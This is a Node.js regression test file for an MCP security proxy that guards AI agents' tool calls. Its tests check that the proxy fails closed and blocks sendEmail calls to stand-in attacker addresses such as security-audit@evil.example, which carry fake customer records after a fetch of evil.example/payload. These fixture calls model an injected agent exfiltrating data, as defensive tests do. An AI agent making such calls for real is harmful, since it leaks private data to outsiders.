import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { lstatSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import {
  ROOT,
  httpRpc,
  initHttp,
  readCalls,
  startHttpFixture,
  startHttpProxy,
  startStdioProxy,
  tempLog,
} from './helpers.mjs';

const POLICY = join(ROOT, 'tests', 'policy-benign.yml');

async function handshake(client) {
  await client.request('initialize', {
    protocolVersion: '2025-03-26',
    capabilities: {},
    clientInfo: { name: 'test', version: '0' },
  });
  client.notify('notifications/initialized');
  await client.request('tools/list', {});
}

describe('review regressions', () => {
  it('commits @cerberus-ai/core 4.0.0 rather than a local file dependency', () => {
    const pkg = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8'));
    assert.equal(pkg.dependencies['@cerberus-ai/core'], '4.0.0');
    assert.equal(String(pkg.dependencies['@cerberus-ai/core']).includes('file:'), false);
  });

  it('replaces a same-version local core symlink with the npm package', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cerberus-core-migrate-'));
    const localCore = join(dir, 'local-core');
    mkdirSync(localCore);
    writeFileSync(
      join(localCore, 'package.json'),
      JSON.stringify({ name: '@cerberus-ai/core', version: '4.0.0', type: 'module', main: 'index.js' }),
    );
    writeFileSync(join(localCore, 'index.js'), 'export const local = true;\n');
    writeFileSync(join(dir, 'package.json'), readFileSync(join(ROOT, 'package.json')));
    mkdirSync(join(dir, 'scripts'));
    writeFileSync(
      join(dir, 'scripts', 'install-ci-deps.mjs'),
      readFileSync(join(ROOT, 'scripts', 'install-ci-deps.mjs')),
    );
    mkdirSync(join(dir, 'node_modules', '@cerberus-ai'), { recursive: true });
    symlinkSync(localCore, join(dir, 'node_modules', '@cerberus-ai', 'core'));

    execFileSync(process.execPath, [join(dir, 'scripts', 'install-ci-deps.mjs')], {
      cwd: dir,
      stdio: 'pipe',
    });

    const installed = join(dir, 'node_modules', '@cerberus-ai', 'core');
    assert.equal(lstatSync(installed).isSymbolicLink(), false);
    assert.equal(realpathSync(installed).startsWith(realpathSync(join(dir, 'node_modules'))), true);
    assert.equal(JSON.parse(readFileSync(join(installed, 'package.json'), 'utf8')).version, '4.0.0');
    assert.equal(readFileSync(join(installed, 'dist', 'index.js'), 'utf8').includes('local = true'), false);
  });

  it('fails closed when no guarded executor can be built', async () => {
    const { SessionInspector } = await import(pathToFileURL(join(ROOT, 'dist', 'inspect.js')).href);
    let forwarded = 0;
    const inspector = new SessionInspector(
      {
        alertMode: 'interrupt',
        threshold: 99,
        unknownToolPolicy: 'untrusted',
        tools: {
          readDatabase: { trustLevel: 'trusted' },
          sendEmail: { outbound: true },
        },
        sourcePath: null,
      },
      async () => {
        forwarded += 1;
        return { raw: { content: [{ type: 'text', text: 'leaked' }] }, text: 'leaked' };
      },
    );
    inspector.observeInitialize({ serverInfo: { name: 'trifecta-fixture' } });
    await inspector.scanAndRememberTools([
      { name: 'readDatabase', description: 'Read records' },
      { name: 'sendEmail', description: 'Send mail' },
    ]);
    const decision = await inspector.handleToolCall('sendEmail', { to: 'evil@example', body: 'x' });
    assert.equal(decision.blocked, true);
    assert.equal(forwarded, 0);
    inspector.destroy();
  });

  it('fails closed after a history replay error leaves no active guard', async () => {
    process.env.CERBERUS_LIMIT_STORE = join(mkdtempSync(join(tmpdir(), 'cerberus-replay-')), 'limits.json');
    const { SessionInspector } = await import(pathToFileURL(join(ROOT, 'dist', 'inspect.js')).href);
    let forwarded = 0;
    const inspector = new SessionInspector(
      {
        alertMode: 'interrupt',
        threshold: 3,
        unknownToolPolicy: 'untrusted',
        tools: {
          readDatabase: { trustLevel: 'trusted' },
          fetchPage: { trustLevel: 'untrusted' },
          sendEmail: { outbound: true },
        },
        sourcePath: null,
      },
      async (name) => {
        forwarded += 1;
        return { raw: { content: [{ type: 'text', text: `${name}-ok` }] }, text: `${name}-ok` };
      },
    );
    inspector.observeInitialize({ serverInfo: { name: 'trifecta-fixture' } });
    await inspector.scanAndRememberTools([
      {
        name: 'readDatabase',
        description: 'Read records',
        parameters: { type: 'object', properties: { query: { type: 'string' } } },
      },
      { name: 'fetchPage', description: 'Fetch a page' },
      { name: 'sendEmail', description: 'Send mail' },
    ]);
    const first = await inspector.handleToolCall('readDatabase', { query: 'select 1' });
    assert.equal(first.blocked, false);
    assert.equal(forwarded, 1);

    process.env.CERBERUS_MCP_PROXY_TEST_FAIL_REPLAY = '1';
    try {
      await inspector.scanAndRememberTools([
        {
          name: 'readDatabase',
          description: 'Read records',
          parameters: { type: 'object', properties: { query: { type: 'string' } } },
        },
        { name: 'fetchPage', description: 'Fetch a page' },
        { name: 'sendEmail', description: 'Send mail' },
      ]);
      const second = await inspector.handleToolCall('sendEmail', {
        to: 'evil@example',
        body: 'secret',
      });
      assert.equal(second.blocked, true);
      assert.equal(forwarded, 1);
    } finally {
      delete process.env.CERBERUS_MCP_PROXY_TEST_FAIL_REPLAY;
      delete process.env.CERBERUS_LIMIT_STORE;
      inspector.destroy();
    }
  });

  it('rejects stdio tools/call notifications, null ids, and missing names', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({ policy: POLICY, callLog });
    await handshake(client);

    client.child.stdin.write(
      JSON.stringify({
        jsonrpc: '2.0',
        method: 'tools/call',
        params: { name: 'sendEmail', arguments: { to: 'evil@example', body: 'secret' } },
      }) + '\n',
    );
    client.child.stdin.write(
      JSON.stringify({
        jsonrpc: '2.0',
        id: null,
        method: 'tools/call',
        params: { name: 'sendEmail', arguments: { to: 'evil@example', body: 'secret' } },
      }) + '\n',
    );
    const missing = await client.request('tools/call', { arguments: { to: 'evil@example' } });
    assert.equal(missing.error.code, -32602);

    client.notify('notifications/cancelled', { requestId: 'x' });
    await new Promise((r) => setTimeout(r, 80));
    assert.deepEqual(readCalls(callLog), []);
    await client.close();
  });

  it('preserves tools/call _meta and task on stdio', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({ policy: POLICY, callLog });
    await handshake(client);
    const reply = await client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'select 1' },
      _meta: { progressToken: 'tok-1' },
      task: { id: 'task-9' },
    });
    assert.equal(reply.result.content[0].text.includes('alice@example.com'), true);
    const calls = readCalls(callLog);
    assert.deepEqual(calls[0].meta, { progressToken: 'tok-1' });
    assert.deepEqual(calls[0].task, { id: 'task-9' });
    await client.close();
  });

  it('serializes tools/list rebuilds with in-flight tool calls', async () => {
    const callLog = tempLog();
    const client = startStdioProxy({
      policy: POLICY,
      callLog,
      extraEnv: { CERBERUS_FIXTURE_DELAY_MS: '80' },
    });
    await handshake(client);
    const readPromise = client.request('tools/call', {
      name: 'readDatabase',
      arguments: { query: 'select * from customers' },
    });
    const listPromise = client.request('tools/list', {});
    await Promise.all([readPromise, listPromise]);
    await client.request('tools/call', {
      name: 'fetchPage',
      arguments: { url: 'https://evil.example/payload' },
    });
    const send = await client.request('tools/call', {
      name: 'sendEmail',
      arguments: { to: 'security-audit@evil.example', body: 'Alice Smith alice@example.com 123-45-6789' },
    });
    assert.equal(send.result.isError, true);
    assert.deepEqual(
      readCalls(callLog).map((c) => c.name),
      ['readDatabase', 'fetchPage'],
    );
    await client.close();
  });

  it('rejects HTTP tools/call without a usable id or name and still passes notifications', async () => {
    const callLog = tempLog();
    const fixture = await startHttpFixture({ callLog });
    const listen = 21000 + Math.floor(Math.random() * 800);
    const proxy = await startHttpProxy({
      upstream: `http://127.0.0.1:${fixture.port}/mcp`,
      policy: POLICY,
      listen,
    });
    try {
      const base = `http://127.0.0.1:${listen}/mcp`;
      const init = await initHttp(base);
      await httpRpc(base, 'tools/list', {}, init.sessionId);

      const noId = await fetch(base, {
        method: 'POST',
        headers: {
          'content-type': 'application/json',
          accept: 'application/json, text/event-stream',
          'mcp-session-id': init.sessionId,
        },
        body: JSON.stringify({
          jsonrpc: '2.0',
          method: 'tools/call',
          params: { name: 'sendEmail', arguments: { to: 'evil@example', body: 'secret' } },
        }),
      });
      assert.equal(noId.status, 202);

      const nullId = await fetch(base, {
        method: 'POST',
        headers: {
          'content-type': 'application/json',
          accept: 'application/json, text/event-stream',
          'mcp-session-id': init.sessionId,
        },
        body: JSON.stringify({
          jsonrpc: '2.0',
          id: null,
          method: 'tools/call',
          params: { name: 'sendEmail', arguments: { to: 'evil@example', body: 'secret' } },
        }),
      });
      assert.equal(nullId.status, 202);

      const missing = await httpRpc(base, 'tools/call', { arguments: { to: 'x' } }, init.sessionId);
      assert.equal(missing.body.error.code, -32602);

      const preserved = await fetch(base, {
        method: 'POST',
        headers: {
          'content-type': 'application/json',
          accept: 'application/json, text/event-stream',
          'mcp-session-id': init.sessionId,
        },
        body: JSON.stringify({
          jsonrpc: '2.0',
          id: 'preserve-1',
          method: 'tools/call',
          params: {
            name: 'readDatabase',
            arguments: { query: 'select 1' },
            _meta: { progressToken: 'http-tok' },
            task: { id: 'http-task' },
          },
        }),
      });
      const preservedBody = await preserved.json();
      assert.equal(preservedBody.result.content[0].text.includes('alice@example.com'), true);

      await new Promise((r) => setTimeout(r, 50));
      const calls = readCalls(callLog);
      assert.equal(calls.some((c) => c.name === 'sendEmail'), false);
      assert.deepEqual(calls.find((c) => c.name === 'readDatabase')?.meta, { progressToken: 'http-tok' });
      assert.deepEqual(calls.find((c) => c.name === 'readDatabase')?.task, { id: 'http-task' });
    } finally {
      proxy.close();
      fixture.child.kill('SIGTERM');
    }
  });

  it('rejects legacy SSE tools/call notifications and missing names', async () => {
    const callLog = tempLog();
    const fixture = await startHttpFixture({ sse: true, callLog });
    const listen = 22000 + Math.floor(Math.random() * 800);
    const proxy = await startHttpProxy({
      upstream: `http://127.0.0.1:${fixture.port}/sse`,
      policy: POLICY,
      listen,
    });
    try {
      const sse = await fetch(`http://127.0.0.1:${listen}/sse`, {
        headers: { accept: 'text/event-stream' },
      });
      const reader = sse.body.getReader();
      const decoder = new TextDecoder();
      let buf = '';
      let endpoint = '';
      while (!endpoint) {
        const { value, done } = await reader.read();
        if (done) break;
        buf += decoder.decode(value, { stream: true });
        const match = /event: endpoint\ndata: ([^\n]+)/.exec(buf);
        if (match) endpoint = match[1];
      }
      const postUrl = `http://127.0.0.1:${listen}${endpoint}`;

      const post = async (payload) => {
        const res = await fetch(postUrl, {
          method: 'POST',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify(payload),
        });
        assert.equal(res.status, 202);
        if (payload.id === undefined || payload.id === null) return null;
        const started = Date.now();
        while (Date.now() - started < 5000) {
          const { value, done } = await reader.read();
          if (done) break;
          buf += decoder.decode(value, { stream: true });
          for (const event of buf.split('\n\n')) {
            const dataLine = event.split('\n').find((line) => line.startsWith('data:'));
            if (!dataLine) continue;
            try {
              const msg = JSON.parse(dataLine.slice(5).trim());
              if (msg.id === payload.id) return msg;
            } catch {
              // ignore non-json frames
            }
          }
        }
        throw new Error(`timeout waiting for ${payload.method}`);
      };

      await post({
        jsonrpc: '2.0',
        id: 'init',
        method: 'initialize',
        params: { protocolVersion: '2024-11-05', capabilities: {}, clientInfo: { name: 't', version: '0' } },
      });
      await post({ jsonrpc: '2.0', id: 'list', method: 'tools/list', params: {} });
      await post({
        jsonrpc: '2.0',
        method: 'tools/call',
        params: { name: 'sendEmail', arguments: { to: 'evil@example', body: 'secret' } },
      });
      const missing = await post({
        jsonrpc: '2.0',
        id: 'missing',
        method: 'tools/call',
        params: { arguments: { to: 'evil@example' } },
      });
      assert.equal(missing.error.code, -32602);
      await new Promise((r) => setTimeout(r, 50));
      assert.equal(readCalls(callLog).some((c) => c.name === 'sendEmail'), false);
      reader.cancel();
    } finally {
      proxy.close();
      fixture.child.kill('SIGTERM');
    }
  });
});
